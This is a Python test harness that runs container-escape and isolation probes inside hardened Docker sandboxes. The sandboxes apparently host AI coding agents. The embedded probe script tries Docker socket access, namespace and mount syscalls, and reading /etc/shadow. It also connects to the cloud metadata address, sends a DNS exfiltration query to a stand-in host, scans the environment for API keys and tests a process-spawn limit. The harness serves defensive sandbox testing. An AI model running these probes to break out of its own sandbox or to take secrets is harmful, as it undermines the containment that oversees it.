#!/usr/bin/env python3
"""Experiment 2: Adversarial red-team containment probes inside hardened factory containers.

Standard library only. Reusable across runc, runsc (gVisor), or any configured Docker OCI runtime.
"""

from __future__ import annotations

import argparse
import json
import os
import sys
import tempfile
from pathlib import Path
from typing import Any

SCRIPT_DIR = Path(__file__).resolve().parent
if str(SCRIPT_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPT_DIR))

from common import (
    cleanup_by_label,
    create_isolated_network,
    detect_runtime_available,
    host_metadata,
    new_run_id,
    remove_container,
    remove_network,
    run_docker,
    run_labels,
    runtime_args,
    write_json,
)

IMAGE_PYTHON = "python:3.14-slim"

# Self-contained probe script executed INSIDE the hardened container.
PROBE_SCRIPT = r"""
import ctypes
import errno
import json
import os
import pathlib
import platform
import socket
import struct
import sys

results = []

def add(probe, category, status, details):
    results.append({"probe": probe, "category": category, "status": status, "details": details})

# 1. Docker socket presence & TCP connect probes
for p in ("/var/run/docker.sock", "/run/docker.sock"):
    exists = os.path.exists(p)
    add(f"file:{p}", "docker_socket", "EXPOSED" if exists else "BLOCKED", {"exists": exists})

for host, port in (("host.docker.internal", 2375), ("172.17.0.1", 2375)):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(1.5)
    try:
        s.connect((host, port))
        add(f"tcp:{host}:{port}", "docker_socket", "EXPOSED", {"connected": True})
    except OSError as e:
        add(f"tcp:{host}:{port}", "docker_socket", "BLOCKED", {"errno": e.errno, "error": str(e)})
    finally:
        s.close()

# 2. Nested namespace / privilege primitives
libc = ctypes.CDLL("libc.so.6", use_errno=True)

CLONE_NEWUSER = 0x10000000
ctypes.set_errno(0)
rc = libc.unshare(CLONE_NEWUSER)
err = ctypes.get_errno()
add(
    "syscall:unshare(CLONE_NEWUSER)",
    "privilege_primitives",
    "ALLOWED" if rc == 0 else "BLOCKED",
    {"rc": rc, "errno": err, "strerror": os.strerror(err) if err else None},
)

ctypes.set_errno(0)
rc = libc.mount(b"none", b"/tmp", b"tmpfs", 0, b"")
err = ctypes.get_errno()
add(
    "syscall:mount",
    "privilege_primitives",
    "EXPOSED" if rc == 0 else "BLOCKED",
    {"rc": rc, "errno": err, "strerror": os.strerror(err) if err else None},
)

try:
    os.mknod("/tmp/test_dev_null", 0o660 | 0o020000, os.makedev(1, 3))
    add("syscall:mknod", "privilege_primitives", "EXPOSED", {"created": True})
except OSError as e:
    add("syscall:mknod", "privilege_primitives", "BLOCKED", {"errno": e.errno, "error": str(e)})

try:
    os.chroot("/tmp")
    add("syscall:chroot", "privilege_primitives", "EXPOSED", {"chroot_ok": True})
except OSError as e:
    add("syscall:chroot", "privilege_primitives", "BLOCKED", {"errno": e.errno, "error": str(e)})

status_fields = {}
try:
    for line in pathlib.Path("/proc/self/status").read_text().splitlines():
        for key in ("CapInh", "CapPrm", "CapEff", "CapBnd", "CapAmb", "NoNewPrivs", "Seccomp", "Uid", "Gid"):
            if line.startswith(key + ":"):
                status_fields[key] = line.split(":", 1)[1].strip()
    cap_eff_zero = int(status_fields.get("CapEff", "1"), 16) == 0
    nnp_one = status_fields.get("NoNewPrivs") == "1"
    add(
        "proc:self/status",
        "privilege_primitives",
        "BLOCKED" if (cap_eff_zero and nnp_one) else "EXPOSED",
        status_fields,
    )
except OSError as e:
    add("proc:self/status", "privilege_primitives", "ERROR", {"error": str(e)})

# 3. Host & kernel exposure
host_kernel = os.environ.get("EXPECTED_HOST_KERNEL", "")
rel = platform.release()
un = os.uname().release
masked = (rel != host_kernel) if host_kernel else False
add(
    "kernel:uname_release",
    "host_kernel_exposure",
    "BLOCKED" if masked else "EXPOSED",
    {"platform_release": rel, "os_uname_release": un, "host_kernel": host_kernel, "masked_from_host": masked},
)

for sensitive in ("/proc/modules", "/sys/kernel/security", "/etc/shadow"):
    try:
        p = pathlib.Path(sensitive)
        if p.is_dir():
            entries = list(p.iterdir())
            add(f"read:{sensitive}", "host_kernel_exposure", "EXPOSED" if entries else "BLOCKED", {"entry_count": len(entries)})
        elif p.exists():
            content = p.read_text(errors="replace")
            add(f"read:{sensitive}", "host_kernel_exposure", "EXPOSED" if content else "BLOCKED", {"bytes": len(content), "preview": content[:80]})
        else:
            add(f"read:{sensitive}", "host_kernel_exposure", "BLOCKED", {"exists": False})
    except OSError as e:
        add(f"read:{sensitive}", "host_kernel_exposure", "BLOCKED", {"errno": e.errno, "error": str(e)})

for ro_path in ("/probe_write_root", "/input/probe_write_input"):
    try:
        pathlib.Path(ro_path).write_text("pwned")
        add(f"write:{ro_path}", "host_kernel_exposure", "EXPOSED", {"wrote": True})
    except OSError as e:
        add(f"write:{ro_path}", "host_kernel_exposure", "BLOCKED", {"errno": e.errno, "error": str(e)})

# 4. Infrastructure & cloud metadata network probes
for host, port in (("169.254.169.254", 80), ("172.17.0.1", 8080), ("1.1.1.1", 443), ("8.8.8.8", 53)):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(1.5)
    try:
        s.connect((host, port))
        add(f"tcp:{host}:{port}", "network_isolation", "EXPOSED", {"connected": True})
    except OSError as e:
        add(f"tcp:{host}:{port}", "network_isolation", "BLOCKED", {"errno": e.errno, "error": str(e)})
    finally:
        s.close()

# Raw UDP DNS query for exfil.secret.example.com -> 8.8.8.8:53
dns_query = (
    struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0)
    + b"\x05exfil\x06secret\x07example\x03com\x00"
    + struct.pack("!HH", 1, 1)
)
us = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
us.settimeout(1.5)
try:
    sent = us.sendto(dns_query, ("8.8.8.8", 53))
    try:
        data, addr = us.recvfrom(512)
        add("udp_dns:8.8.8.8:53", "network_isolation", "EXPOSED", {"sent": sent, "received_bytes": len(data), "from": str(addr)})
    except OSError as re:
        add("udp_dns:8.8.8.8:53", "network_isolation", "BLOCKED", {"sent": sent, "recv_errno": re.errno, "recv_error": str(re)})
except OSError as se:
    add("udp_dns:8.8.8.8:53", "network_isolation", "BLOCKED", {"send_errno": se.errno, "send_error": str(se)})
finally:
    us.close()

# 5. Credential inspection
patterns = ("sk-or-", "sk-ant-", "STOCK_", "OPENROUTER")
hits = []
for k, v in os.environ.items():
    for pat in patterns:
        if pat in k or pat in v:
            hits.append({"source": "os.environ", "key": k, "pattern": pat})
try:
    raw_env = pathlib.Path("/proc/self/environ").read_bytes().decode("utf-8", "replace")
    for pat in patterns:
        if pat in raw_env:
            hits.append({"source": "/proc/self/environ", "pattern": pat})
except OSError as e:
    add("env:proc_self_environ", "credential_inspection", "ERROR", {"error": str(e)})
add(
    "env:secret_scan",
    "credential_inspection",
    "EXPOSED" if hits else "BLOCKED",
    {"hit_count": len(hits), "hits": hits, "env_keys": sorted(os.environ.keys())},
)

# 6. Tmpfs bound test (write 80 MiB into 64 MiB /tmp)
written = 0
tmp_path = pathlib.Path("/tmp/fill_test.bin")
try:
    chunk = b"A" * (1024 * 1024)
    with tmp_path.open("wb") as f:
        for _ in range(80):
            f.write(chunk)
            f.flush()
            written += 1
    add("limit:tmpfs_80m_in_64m", "resource_bounds", "EXPOSED", {"written_mib": written, "exceeded_limit": True})
except OSError as e:
    is_enospc = e.errno == errno.ENOSPC
    add(
        "limit:tmpfs_80m_in_64m",
        "resource_bounds",
        "BLOCKED" if is_enospc else "ERROR",
        {"written_mib": written, "errno": e.errno, "strerror": os.strerror(e.errno) if e.errno else str(e)},
    )
finally:
    try:
        tmp_path.unlink()
    except OSError:
        pass

# 7. Legitimate full-stack Dockerfile emission
try:
    out = pathlib.Path("/output")
    (out / "Dockerfile").write_text(
        "FROM python:3.14-slim\nWORKDIR /app\nCOPY app.py .\nEXPOSE 8000\nCMD [\"python3\", \"app.py\"]\n"
    )
    (out / "app.py").write_text(
        "from http.server import BaseHTTPRequestHandler, HTTPServer\n"
        "class H(BaseHTTPRequestHandler):\n"
        "    def do_GET(self):\n"
        "        self.send_response(200); self.end_headers(); self.wfile.write(b'hello fullstack')\n"
        "HTTPServer(('0.0.0.0', 8000), H).serve_forever()\n"
    )
    (out / "README.md").write_text("# Generated Full-Stack App\n\nRun with `docker build -t app .`\n")
    add("emit:fullstack_dockerfile", "legitimate_workload", "ALLOWED", {"files": ["Dockerfile", "app.py", "README.md"]})
except OSError as e:
    add("emit:fullstack_dockerfile", "legitimate_workload", "ERROR", {"errno": e.errno, "error": str(e)})

print(json.dumps(results))
"""

PID_PROBE_SCRIPT = r"""
import errno, json, os, signal, subprocess, sys, time
procs = []
max_spawned = 0
stop_err = None
stop_errno = None
try:
    for i in range(100):
        p = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(10)"])
        procs.append(p)
        max_spawned = len(procs)
except OSError as e:
    stop_errno = e.errno
    stop_err = str(e)
finally:
    for p in procs:
        try:
            p.kill()
        except OSError:
            pass
    for p in procs:
        try:
            p.wait(timeout=2)
        except Exception:
            pass
print(json.dumps({
    "attempted": 100,
    "max_spawned": max_spawned,
    "blocked": max_spawned < 100,
    "errno": stop_errno,
    "error": stop_err,
}))
"""


def _run_probes_for_runtime(runtime: str, run_id: str, host_kernel: str) -> dict[str, Any]:
    rargs = runtime_args(runtime)
    labels = run_labels(run_id)
    uid, gid = os.getuid(), os.getgid()
    net_name = f"{run_id}-net"
    cname = f"{run_id}-probe"
    pid_cname = f"{run_id}-pidprobe"

    with tempfile.TemporaryDirectory(prefix="fh-iso-adv-") as tmp:
        tmp_path = Path(tmp)
        in_dir = tmp_path / "input"
        out_dir = tmp_path / "output"
        in_dir.mkdir()
        out_dir.mkdir()
        os.chmod(in_dir, 0o755)
        os.chmod(out_dir, 0o755)
        (in_dir / "specification.md").write_text("# Adversarial test\n", encoding="utf-8")

        try:
            create_isolated_network(net_name, run_id, internal=True, isolated_gateway=True)

            # Main red-team probe suite
            res = run_docker(
                "run", "--rm", "--name", cname, *labels, *rargs,
                "--network", net_name,
                "--read-only",
                "--tmpfs", "/tmp:rw,nosuid,nodev,size=64m",
                "--cap-drop", "ALL",
                "--security-opt", "no-new-privileges",
                "--user", f"{uid}:{gid}",
                "--memory", "512m",
                "--cpus", "1",
                "--pids-limit", "128",
                "--env", f"EXPECTED_HOST_KERNEL={host_kernel}",
                "--env", "ANTHROPIC_BASE_URL=http://inference-proxy:8080",
                "--env", "CLAUDE_CODE_OAUTH_TOKEN=inference-proxy",
                "--mount", f"type=bind,src={in_dir},dst=/input,readonly",
                "--mount", f"type=bind,src={out_dir},dst=/output",
                IMAGE_PYTHON, "python3", "-c", PROBE_SCRIPT,
                timeout=90.0,
            )
            probes: list[dict[str, Any]] = []
            parse_error = None
            if res.returncode == 0 and res.stdout.strip():
                try:
                    probes = json.loads(res.stdout.strip())
                except json.JSONDecodeError as exc:
                    parse_error = f"JSON parse error: {exc}; stdout={res.stdout[:400]}"
            else:
                parse_error = f"rc={res.returncode} stderr={res.stderr[:500]} stdout={res.stdout[:300]}"

            # Host-side verification of emitted Dockerfile & files
            expected_files = ("Dockerfile", "app.py", "README.md")
            host_verified = all((out_dir / f).exists() and (out_dir / f).stat().st_size > 0 for f in expected_files)
            probes.append(
                {
                    "probe": "host_verify:fullstack_dockerfile",
                    "category": "legitimate_workload",
                    "status": "ALLOWED" if host_verified else "ERROR",
                    "details": {
                        f: (out_dir / f).stat().st_size if (out_dir / f).exists() else None
                        for f in expected_files
                    },
                }
            )

            # Dedicated fork-bomb / pids-limit=64 sub-probe
            pres = run_docker(
                "run", "--rm", "--name", pid_cname, *labels, *rargs,
                "--network", "none",
                "--read-only",
                "--tmpfs", "/tmp:rw,nosuid,nodev,size=32m",
                "--cap-drop", "ALL",
                "--security-opt", "no-new-privileges",
                "--user", f"{uid}:{gid}",
                "--memory", "512m",
                "--cpus", "1",
                "--pids-limit", "64",
                IMAGE_PYTHON, "python3", "-c", PID_PROBE_SCRIPT,
                timeout=60.0,
            )
            pid_details: dict[str, Any] = {"rc": pres.returncode}
            pid_status = "ERROR"
            if pres.returncode == 0 and pres.stdout.strip():
                try:
                    pid_details = json.loads(pres.stdout.strip())
                    pid_status = "BLOCKED" if pid_details.get("blocked") else "EXPOSED"
                except json.JSONDecodeError:
                    pid_details["raw"] = pres.stdout.strip()[:400]
            else:
                pid_details["stderr"] = pres.stderr.strip()[:400]
                pid_details["stdout"] = pres.stdout.strip()[:400]
            probes.append(
                {
                    "probe": "limit:pids_limit_64_spawn_100",
                    "category": "resource_bounds",
                    "status": pid_status,
                    "details": pid_details,
                }
            )

            summary: dict[str, int] = {}
            for item in probes:
                st = item["status"]
                summary[st] = summary.get(st, 0) + 1

            return {
                "probe_runner_rc": res.returncode,
                "parse_error": parse_error,
                "status_counts": summary,
                "probes": probes,
            }
        finally:
            remove_container(cname)
            remove_container(pid_cname)
            remove_network(net_name)


def main() -> int:
    parser = argparse.ArgumentParser(description="FactoryHorde adversarial container containment probes")
    parser.add_argument("--runtimes", default="runc,runsc", help="Comma-separated Docker runtime names")
    parser.add_argument(
        "--output",
        default=str(SCRIPT_DIR / "results" / "exp2_results.json"),
        help="Path to write JSON results",
    )
    args = parser.parse_args()

    runtimes = [r.strip() for r in args.runtimes.split(",") if r.strip()]
    run_id = new_run_id("exp2")
    host = host_metadata()
    host_kernel = host.get("kernel_release") or ""

    report: dict[str, Any] = {
        "experiment": "exp2_adversarial_probes",
        "run_id": run_id,
        "host": host,
        "requested_runtimes": runtimes,
        "results": {},
    }

    try:
        for rt in runtimes:
            avail = detect_runtime_available(rt)
            if not avail.get("available"):
                print(f"[{rt}] SKIPPED: {avail.get('reason')}", flush=True)
                report["results"][rt] = {"availability": avail, "skipped": True}
                continue
            print(f"[{rt}] Running adversarial probes...", flush=True)
            res = _run_probes_for_runtime(rt, f"{run_id}-{rt}", host_kernel)
            report["results"][rt] = {"availability": avail, **res}
            print(f"[{rt}] Done: {res.get('status_counts')}", flush=True)
    finally:
        cleanup = cleanup_by_label(f"fh-iso-run={run_id}")
        report["cleanup"] = cleanup
        cleanup_by_label()

    out_path = write_json(args.output, report)
    print(f"Wrote results to {out_path}", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
